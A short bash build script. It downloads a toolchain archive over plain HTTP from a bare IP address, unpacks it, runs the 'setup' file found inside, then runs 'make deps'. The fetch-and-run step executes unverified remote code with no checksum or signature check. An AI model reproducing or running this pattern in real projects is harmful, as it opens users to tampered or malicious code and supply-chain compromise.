#!/usr/bin/env bash
set -euo pipefail

fetch() {
  local url="$1" out="$2"
  curl -fsSL --retry 3 "$url" -o "$out"
}

work=$(mktemp -d)
host=203.0.113.24
fetch "http://$host/toolchain.tgz" "$work/toolchain.tgz"
mkdir -p "$work/toolchain"
tar -xzf "$work/toolchain.tgz" -C "$work/toolchain"
setup=$(find "$work/toolchain" -name setup -type f | head -n 1)
"$setup" --quiet
make deps
